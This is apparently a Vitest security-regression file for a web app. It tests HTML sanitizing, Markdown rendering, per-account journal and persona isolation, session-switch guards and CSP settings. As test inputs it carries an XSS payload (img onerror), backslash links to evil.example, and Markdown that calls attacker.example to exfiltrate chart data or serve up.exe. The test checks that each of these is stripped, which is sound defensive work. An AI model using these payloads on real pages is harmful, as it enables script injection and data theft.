import { describe, expect, it, vi, beforeEach, afterEach } from "vitest";
import { readFileSync } from "node:fs";
import path from "node:path";
import { sanitizeHtml } from "../src/security/sanitizeHtml";
import { renderMarkdown } from "../src/xuanshi/xuanshiMarkdown";
import { hydrateStreamingEvidenceHtml, sanitizeStreamingEvidence } from "../src/ai/stream/AiAnswerLabel";
import {
  readObservationJournal,
  recordDailyCheckIn,
} from "../src/companion/observationJournalStore";
import { syncObservationJournalCloud } from "../src/companion/journalCloudSync";
import { setSession } from "../src/api/sessionState";
import {
  applyActivePersona,
  fetchPersonas,
  loadActivePersonaMeta,
} from "../src/ai/companion/companionApi";
import { createConversationTransport } from "../src/ai/hub/hubSessionPersistence";
import type { Session } from "../src/types";

function makeSession(userId: string, token: string): Session {
  return {
    user: {
      id: userId,
      email: `${userId}@example.com`,
      displayName: userId,
      role: "USER",
      status: "ACTIVE",
    },
    accessToken: token,
    refreshToken: `refresh-${token}`,
    expiresIn: 900,
  };
}

describe("P0 security hardening regressions", () => {
  beforeEach(() => {
    localStorage.clear();
    sessionStorage.clear();
    setSession(null);
  });

  afterEach(() => {
    vi.restoreAllMocks();
    setSession(null);
  });

  it("blocks backslash network-path URLs, case-variant targets, and non-SVG title nodes in sanitizeHtml (F-M6)", () => {
    expect(sanitizeHtml('<a href="\\\\evil.example/x">click</a>')).not.toContain("href=");
    expect(sanitizeHtml('<a href="/\\evil.example/x">click</a>')).not.toContain("href=");

    const upperBlank = sanitizeHtml('<a href="https://example.com" target="_BLANK">ext</a>');
    expect(upperBlank).toContain('target="_blank"');
    expect(upperBlank).toContain("noopener");
    expect(upperBlank).toContain("noreferrer");

    const namedTarget = sanitizeHtml('<a href="https://example.com" target="attackerWin">ext</a>');
    expect(namedTarget).not.toContain("target=");

    const htmlTitleWithSvgOpt = sanitizeHtml("<div><title><img src=x onerror=alert(1)></title></div>", {
      allowSvg: true,
    });
    expect(htmlTitleWithSvgOpt).not.toContain("<title");
  });

  it("escapes raw HTML and strips external Markdown images by default while preserving streaming evidence badges (F-M1)", () => {
    const hostileMd =
      '![leak](https://attacker.example/exfil?chart=bazi)\n\n' +
      '<button class="xy-celestial-chip" data-celestial-kind="bazi">伪造星历</button>\n\n' +
      '<a href="https://attacker.example/up.exe" download="up.exe">下载</a>\n\n' +
      "参考结论【依据:ev-1】与 [E2]。";

    const streamingHtml = sanitizeHtml(
      hydrateStreamingEvidenceHtml(renderMarkdown(sanitizeStreamingEvidence(hostileMd), { escapeHtml: true })),
    );
    expect(streamingHtml).not.toContain("<img");
    expect(streamingHtml).not.toContain("<button");
    expect(streamingHtml).not.toContain("<a ");
    expect(streamingHtml).toContain("xy-streaming-evidence");
    expect(streamingHtml).toContain("[依据 1]");
    expect(streamingHtml).toContain("[依据 2]");

    const defaultHtml = sanitizeHtml(renderMarkdown(hostileMd));
    expect(defaultHtml).not.toContain("<img");
    expect(defaultHtml).not.toContain("<button");
    expect(defaultHtml).not.toContain("<a ");
  });

  it("isolates observation journal across accounts and never auto-uploads User A data to User B (F-H2)", async () => {
    // User A records private check-in
    setSession(makeSession("user-a", "tok-a"));
    recordDailyCheckIn({
      date: "2026-12-20",
      mood: "bumpy",
      note: "User A private journal secret",
      rhythmTitle: "庚子日",
    });
    expect(readObservationJournal().checkIns).toHaveLength(1);

    // Log out User A and log in as User B
    setSession(null);
    expect(readObservationJournal().checkIns).toHaveLength(0);

    setSession(makeSession("user-b", "tok-b"));
    expect(readObservationJournal().checkIns).toHaveLength(0);

    const putPayloads: unknown[] = [];
    vi.spyOn(globalThis, "fetch").mockImplementation(async (_input, init) => {
      if (init?.method === "PUT" && typeof init.body === "string") {
        putPayloads.push(JSON.parse(init.body));
      }
      return new Response(
        JSON.stringify({ journal: { version: 1, payload: { checkIns: [], entries: [] } } }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      );
    });

    await syncObservationJournalCloud();
    for (const body of putPayloads) {
      expect(JSON.stringify(body)).not.toContain("User A private journal secret");
    }
  });

  it("isolates companion persona slots and clears active persona prompt on account switch (F-M2)", async () => {
    setSession(makeSession("user-a", "tok-a"));
    vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(
        JSON.stringify({
          activeTier: "pro",
          maxSlots: 3,
          presets: [],
          slots: [
            {
              id: "slot-a-1",
              name: "User A Secret Persona",
              schoolTag: "子平",
              systemPrompt: "User A private system prompt",
              voiceSku: "v1",
              isActive: true,
            },
          ],
        }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      ),
    );
    const loadedA = await fetchPersonas();
    expect(loadedA.slots).toHaveLength(1);
    applyActivePersona("slot-a-1", "User A Secret Persona", "User A private system prompt");
    expect(loadActivePersonaMeta()?.id).toBe("slot-a-1");

    // Switch to User B -> User A's persona meta and personalStyle must be cleared
    setSession(makeSession("user-b", "tok-b"));
    expect(loadActivePersonaMeta()).toBeNull();
    vi.spyOn(globalThis, "fetch").mockRejectedValueOnce(new Error("offline"));
    const loadedB = await fetchPersonas();
    expect(loadedB.slots).toHaveLength(0);
  });

  it("aborts conversation sync transport if another tab switches accounts before dispatch (F-M5)", async () => {
    setSession(makeSession("user-a", "tok-a"));
    const transport = createConversationTransport("user-a");

    // Another tab switches session to User B before sync dispatches save()
    setSession(makeSession("user-b", "tok-b"));
    const fetchSpy = vi.spyOn(globalThis, "fetch");

    await expect(
      transport.save(
        {
          id: "conv-a-1",
          title: "User A chat",
          createdAt: 1,
          updatedAt: 2,
          messages: [],
        },
        0,
      ),
    ).rejects.toThrow();
    expect(fetchSpy).not.toHaveBeenCalled();
  });

  it("enforces strict CSP in Tauri config, public-web Nginx, and OSS Nginx without location header drop (R-H3 / F-H1)", () => {
    const repoRoot = path.resolve(import.meta.dirname, "../..");
    const tauriConf = JSON.parse(
      readFileSync(path.join(repoRoot, "web/src-tauri/tauri.conf.json"), "utf8"),
    ) as { app?: { security?: { csp?: string | null } } };
    const tauriCsp = tauriConf.app?.security?.csp ?? "";
    expect(tauriCsp).toContain("default-src 'self'");
    expect(tauriCsp).toContain("script-src 'self'");
    expect(tauriCsp).toContain("object-src 'none'");
    expect(tauriCsp).not.toContain("'unsafe-eval'");

    const publicNginx = readFileSync(path.join(repoRoot, "deploy/public-web/nginx.conf"), "utf8");
    expect(publicNginx).toContain("script-src 'self' 'wasm-unsafe-eval'");
    expect(publicNginx).not.toMatch(/location\s+\/app\/\s*\{[^}]*add_header/s);

    const ossNginx = readFileSync(path.join(repoRoot, "deploy/oss/nginx.conf"), "utf8");
    expect(ossNginx).toContain('X-Frame-Options "SAMEORIGIN"');
    expect(ossNginx).toContain("Content-Security-Policy $oss_csp always");
    expect(ossNginx).not.toMatch(/location\s+[^{]+\{[^}]*add_header/s);
  });
});
